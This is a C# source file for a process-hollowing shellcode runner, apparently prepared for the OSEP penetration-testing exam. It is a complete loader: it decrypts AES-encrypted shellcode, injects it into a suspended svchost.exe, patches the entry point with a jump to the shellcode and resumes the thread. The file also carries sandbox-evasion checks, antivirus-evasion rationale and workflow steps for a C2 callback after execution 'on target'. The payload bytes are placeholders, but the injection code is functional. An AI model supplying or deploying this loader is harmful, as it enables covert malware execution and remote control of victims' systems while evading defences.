/*
╔══════════════════════════════════════════════════════════════════════════════╗
║     SHELLCODE RUNNER - Process Hollowing with AES-256 Decryption             ║
║                            OSEP Exam Ready                                   ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  Description: Process hollowing with AES-256-CBC encrypted shellcode         ║
║  Encryption:  AES-256-CBC with PBKDF2-SHA256 key derivation                  ║
║  Detection:   LOW - Encrypted shellcode + process hollowing                  ║
║  Use Case:    Primary injection method for OSEP exam                         ║
╠══════════════════════════════════════════════════════════════════════════════╣
║  WHY AES OVER XOR:                                                           ║
║  - XOR is trivially reversible by AV                                         ║
║  - AES provides real cryptographic protection                                ║
║  - PBKDF2 makes brute-force key recovery infeasible                         ║
║  - Encrypted shellcode has high entropy (looks like random data)            ║
╚══════════════════════════════════════════════════════════════════════════════╝

COMPILATION:
  Visual Studio:  Build -> Release -> x64
  Command Line:   
    C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe ^
      /target:exe /platform:x64 /unsafe ^
      /out:beacon.exe ^
      05_aes_process_hollowing.cs

USAGE:
  1. Generate shellcode from Adaptix C2 (Format: Shellcode)
  2. Encrypt with: python3 aes_encoder.py agent.bin -p "YourPassword"
  3. Copy encrypted arrays into this file
  4. Compile and execute
*/

using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography;

namespace AESProcessHollowing
{
    class Program
    {
        // ============================================================
        // STRUCTURES FOR PROCESS HOLLOWING
        // ============================================================
        
        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct STARTUPINFO
        {
            public Int32 cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public Int32 dwX;
            public Int32 dwY;
            public Int32 dwXSize;
            public Int32 dwYSize;
            public Int32 dwXCountChars;
            public Int32 dwYCountChars;
            public Int32 dwFillAttribute;
            public Int32 dwFlags;
            public Int16 wShowWindow;
            public Int16 cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput;
            public IntPtr hStdOutput;
            public IntPtr hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_INFORMATION
        {
            public IntPtr hProcess;
            public IntPtr hThread;
            public int dwProcessId;
            public int dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        struct PROCESS_BASIC_INFORMATION
        {
            public IntPtr Reserved1;
            public IntPtr PebAddress;
            public IntPtr Reserved2;
            public IntPtr Reserved3;
            public IntPtr UniquePid;
            public IntPtr MoreReserved;
        }

        // ============================================================
        // P/INVOKE DECLARATIONS
        // ============================================================
        
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CreateProcess(
            string lpApplicationName,
            string lpCommandLine,
            IntPtr lpProcessAttributes,
            IntPtr lpThreadAttributes,
            bool bInheritHandles,
            uint dwCreationFlags,
            IntPtr lpEnvironment,
            string lpCurrentDirectory,
            [In] ref STARTUPINFO lpStartupInfo,
            out PROCESS_INFORMATION lpProcessInformation
        );

        [DllImport("ntdll.dll", CallingConvention = CallingConvention.StdCall)]
        static extern int ZwQueryInformationProcess(
            IntPtr hProcess,
            int procInformationClass,
            ref PROCESS_BASIC_INFORMATION procInformation,
            uint ProcInfoLen,
            ref uint retlen
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool ReadProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            [Out] byte[] lpBuffer,
            int dwSize,
            out IntPtr lpNumberOfBytesRead
        );

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteProcessMemory(
            IntPtr hProcess,
            IntPtr lpBaseAddress,
            byte[] lpBuffer,
            int nSize,
            out IntPtr lpNumberOfBytesWritten
        );

        [DllImport("kernel32.dll", SetLastError = true, ExactSpelling = true)]
        static extern IntPtr VirtualAllocEx(
            IntPtr hProcess,
            IntPtr lpAddress,
            uint dwSize,
            uint flAllocationType,
            uint flProtect
        );

        [DllImport("kernel32.dll")]
        static extern uint ResumeThread(IntPtr hThread);

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);

        // ============================================================
        // CONSTANTS
        // ============================================================
        
        private const uint CREATE_SUSPENDED = 0x00000004;
        private const uint MEM_COMMIT = 0x1000;
        private const uint MEM_RESERVE = 0x2000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const int ProcessBasicInformation = 0;

        // ============================================================
        // AES ENCRYPTION PARAMETERS
        // Replace these with output from aes_encoder.py
        // ============================================================
        
        // Password used for key derivation (CHANGE THIS!)
        private static string aesPassword = "OSEPPassword2024!";
        
        // PBKDF2 iterations (must match encoder)
        private static int aesIterations = 100000;
        
        // Salt for key derivation (16 bytes) - FROM ENCODER
        private static byte[] aesSalt = new byte[16] {
            // PLACEHOLDER - Replace with your salt from aes_encoder.py
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        
        // Initialization Vector (16 bytes) - FROM ENCODER
        private static byte[] aesIV = new byte[16] {
            // PLACEHOLDER - Replace with your IV from aes_encoder.py
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };
        
        // Encrypted shellcode - FROM ENCODER
        // python3 aes_encoder.py agent.bin -p "OSEPPassword2024!"
        private static byte[] encryptedShellcode = new byte[16] {
            // PLACEHOLDER - Replace with your encrypted shellcode
            0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,
            0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f
        };

        // ============================================================
        // AES DECRYPTION METHOD
        // ============================================================
        
        /// <summary>
        /// Decrypt AES-256-CBC encrypted shellcode
        /// Uses PBKDF2-SHA256 for key derivation (compatible with encoder)
        /// </summary>
        private static byte[] AESDecrypt(byte[] encrypted, string password, byte[] salt, byte[] iv, int iterations)
        {
            // Derive 256-bit key using PBKDF2-SHA256
            using (var keyDerivation = new Rfc2898DeriveBytes(password, salt, iterations, HashAlgorithmName.SHA256))
            {
                byte[] key = keyDerivation.GetBytes(32); // 256 bits = 32 bytes
                
                using (Aes aes = Aes.Create())
                {
                    aes.Key = key;
                    aes.IV = iv;
                    aes.Mode = CipherMode.CBC;
                    aes.Padding = PaddingMode.PKCS7;
                    
                    using (var decryptor = aes.CreateDecryptor())
                    {
                        return decryptor.TransformFinalBlock(encrypted, 0, encrypted.Length);
                    }
                }
            }
        }

        // ============================================================
        // EVASION CHECKS (Optional but recommended)
        // ============================================================
        
        /// <summary>
        /// Basic sandbox evasion - sleep and check if time passes
        /// </summary>
        private static bool SandboxCheck()
        {
            // Check 1: Sleep test (sandboxes often skip sleep)
            DateTime before = DateTime.Now;
            System.Threading.Thread.Sleep(2000); // 2 second sleep
            DateTime after = DateTime.Now;
            
            // If less than 1.5 seconds passed, we're in a sandbox
            if ((after - before).TotalSeconds < 1.5)
            {
                return false; // Sandbox detected
            }
            
            // Check 2: Minimum processor count (VMs often have 1-2)
            if (Environment.ProcessorCount < 2)
            {
                return false; // Possible sandbox
            }
            
            return true; // Looks like real system
        }

        // ============================================================
        // MAIN EXECUTION
        // ============================================================
        
        static void Main(string[] args)
        {
            Console.WriteLine("[*] AES Process Hollowing Shellcode Runner");
            Console.WriteLine("[*] OSEP Edition - Adaptix C2 Compatible");
            Console.WriteLine();
            
            // Optional: Sandbox evasion check
            // Uncomment to enable (may slow down execution)
            /*
            Console.WriteLine("[*] Performing sandbox checks...");
            if (!SandboxCheck())
            {
                Console.WriteLine("[-] Sandbox detected, exiting");
                return;
            }
            Console.WriteLine("[+] Sandbox checks passed");
            */
            
            // Target process for hollowing
            // Using svchost.exe - many instances running, blends in
            string targetPath = @"C:\Windows\System32\svchost.exe";
            Console.WriteLine($"[*] Target process: {targetPath}");
            
            // === DECRYPT SHELLCODE ===
            Console.WriteLine("[*] Decrypting shellcode with AES-256-CBC...");
            Console.WriteLine($"[*] Password: {aesPassword.Substring(0, 4)}****");
            Console.WriteLine($"[*] Iterations: {aesIterations}");
            
            byte[] shellcode;
            try
            {
                shellcode = AESDecrypt(encryptedShellcode, aesPassword, aesSalt, aesIV, aesIterations);
                Console.WriteLine($"[+] Decrypted shellcode: {shellcode.Length} bytes");
                
                // Verify decryption (check for common shellcode start bytes)
                // x64 shellcode often starts with 0xFC (cld instruction)
                if (shellcode.Length > 0)
                {
                    Console.WriteLine($"[*] First bytes: {shellcode[0]:X2} {shellcode[1]:X2} {shellcode[2]:X2}");
                }
            }
            catch (Exception ex)
            {
                Console.WriteLine($"[-] Decryption failed: {ex.Message}");
                Console.WriteLine("[-] Check password, salt, IV, and iterations match encoder");
                return;
            }
            
            // === CREATE SUSPENDED PROCESS ===
            Console.WriteLine("[*] Creating suspended process...");
            
            STARTUPINFO si = new STARTUPINFO();
            PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
            
            bool result = CreateProcess(
                null,
                targetPath,
                IntPtr.Zero,
                IntPtr.Zero,
                false,
                CREATE_SUSPENDED,
                IntPtr.Zero,
                null,
                ref si,
                out pi
            );
            
            if (!result)
            {
                Console.WriteLine($"[-] Failed to create process (Error: {Marshal.GetLastWin32Error()})");
                return;
            }
            Console.WriteLine($"[+] Created suspended process (PID: {pi.dwProcessId})");
            
            // === GET PEB ADDRESS ===
            PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
            uint returnLength = 0;
            
            int status = ZwQueryInformationProcess(
                pi.hProcess,
                ProcessBasicInformation,
                ref pbi,
                (uint)Marshal.SizeOf(pbi),
                ref returnLength
            );
            
            if (status != 0)
            {
                Console.WriteLine($"[-] ZwQueryInformationProcess failed (Status: 0x{status:X8})");
                return;
            }
            Console.WriteLine($"[+] PEB Address: 0x{pbi.PebAddress.ToInt64():X}");
            
            // === READ IMAGE BASE ADDRESS FROM PEB ===
            // Image base is at PEB + 0x10 (64-bit)
            IntPtr imageBaseOffset = (IntPtr)(pbi.PebAddress.ToInt64() + 0x10);
            byte[] imageBaseBuffer = new byte[8];
            IntPtr bytesRead;
            
            ReadProcessMemory(
                pi.hProcess,
                imageBaseOffset,
                imageBaseBuffer,
                imageBaseBuffer.Length,
                out bytesRead
            );
            
            IntPtr imageBase = (IntPtr)BitConverter.ToInt64(imageBaseBuffer, 0);
            Console.WriteLine($"[+] Image Base: 0x{imageBase.ToInt64():X}");
            
            // === READ PE HEADERS ===
            byte[] peHeaderBuffer = new byte[0x200];
            ReadProcessMemory(
                pi.hProcess,
                imageBase,
                peHeaderBuffer,
                peHeaderBuffer.Length,
                out bytesRead
            );
            
            // Get entry point offset from PE header
            // e_lfanew is at offset 0x3C
            uint e_lfanew = BitConverter.ToUInt32(peHeaderBuffer, 0x3C);
            
            // Entry point RVA is at PE header + 0x28 (for 64-bit)
            uint entryPointRva = BitConverter.ToUInt32(peHeaderBuffer, (int)(e_lfanew + 0x28));
            IntPtr entryPoint = (IntPtr)(imageBase.ToInt64() + entryPointRva);
            Console.WriteLine($"[+] Entry Point: 0x{entryPoint.ToInt64():X}");
            
            // === ALLOCATE MEMORY FOR SHELLCODE ===
            IntPtr shellcodeAddr = VirtualAllocEx(
                pi.hProcess,
                IntPtr.Zero,
                (uint)shellcode.Length,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_EXECUTE_READWRITE
            );
            
            if (shellcodeAddr == IntPtr.Zero)
            {
                Console.WriteLine($"[-] VirtualAllocEx failed (Error: {Marshal.GetLastWin32Error()})");
                return;
            }
            Console.WriteLine($"[+] Shellcode allocated at: 0x{shellcodeAddr.ToInt64():X}");
            
            // === WRITE SHELLCODE ===
            IntPtr bytesWritten;
            WriteProcessMemory(
                pi.hProcess,
                shellcodeAddr,
                shellcode,
                shellcode.Length,
                out bytesWritten
            );
            Console.WriteLine($"[+] Wrote {bytesWritten.ToInt64()} bytes");
            
            // === WRITE JUMP TO SHELLCODE AT ENTRY POINT ===
            // We overwrite the entry point with a JMP to our shellcode
            // mov rax, <shellcode_addr>; jmp rax
            // 48 B8 <8 bytes addr> FF E0
            
            byte[] jumpCode = new byte[12];
            jumpCode[0] = 0x48;  // mov rax,
            jumpCode[1] = 0xB8;  // imm64
            
            byte[] addrBytes = BitConverter.GetBytes(shellcodeAddr.ToInt64());
            Array.Copy(addrBytes, 0, jumpCode, 2, 8);
            
            jumpCode[10] = 0xFF; // jmp rax
            jumpCode[11] = 0xE0;
            
            WriteProcessMemory(
                pi.hProcess,
                entryPoint,
                jumpCode,
                jumpCode.Length,
                out bytesWritten
            );
            Console.WriteLine("[+] Patched entry point with jump to shellcode");
            
            // === RESUME THREAD ===
            Console.WriteLine("[*] Resuming thread...");
            uint resumeResult = ResumeThread(pi.hThread);
            if (resumeResult == 0xFFFFFFFF)
            {
                Console.WriteLine($"[-] ResumeThread failed (Error: {Marshal.GetLastWin32Error()})");
                return;
            }
            
            Console.WriteLine("[+] Thread resumed - Process hollowing complete!");
            Console.WriteLine("[+] Shellcode executing in target process");
            
            // === CLEANUP ===
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            
            // Clear sensitive data from memory
            Array.Clear(shellcode, 0, shellcode.Length);
        }
    }
}

/*
╔══════════════════════════════════════════════════════════════════════════════╗
║                    PROCESS HOLLOWING + AES FLOW                              ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  1. AESDecrypt()                 Decrypt shellcode with PBKDF2 derived key   ║
║              │                                                               ║
║              ▼                                                               ║
║  2. CreateProcess (SUSPENDED)    Create target process in suspended state    ║
║              │                                                               ║
║              ▼                                                               ║
║  3. ZwQueryInformationProcess    Get PEB address                             ║
║              │                                                               ║
║              ▼                                                               ║
║  4. ReadProcessMemory            Read image base from PEB                    ║
║              │                                                               ║
║              ▼                                                               ║
║  5. ReadProcessMemory            Read PE headers, get entry point            ║
║              │                                                               ║
║              ▼                                                               ║
║  6. VirtualAllocEx               Allocate memory for shellcode               ║
║              │                                                               ║
║              ▼                                                               ║
║  7. WriteProcessMemory           Write decrypted shellcode                   ║
║              │                                                               ║
║              ▼                                                               ║
║  8. WriteProcessMemory           Patch entry point with JMP                  ║
║              │                                                               ║
║              ▼                                                               ║
║  9. ResumeThread                 Resume → executes shellcode                 ║
║                                                                              ║
╚══════════════════════════════════════════════════════════════════════════════╝

RECOMMENDED TARGET BINARIES:
  - C:\Windows\System32\svchost.exe (default, many instances running)
  - C:\Windows\System32\RuntimeBroker.exe (common on Win10/11)
  - C:\Windows\System32\dllhost.exe (COM surrogate)

WORKFLOW:
  1. Generate shellcode: Adaptix → Agents → Generate → Shellcode
  2. Encrypt: python3 aes_encoder.py agent.bin -p "YourPassword"
  3. Copy aesSalt, aesIV, encryptedShellcode arrays to this file
  4. Update aesPassword to match encoder password
  5. Compile: csc.exe /target:exe /platform:x64 /unsafe /out:beacon.exe file.cs
  6. Execute on target
  7. Check Adaptix for callback!
*/
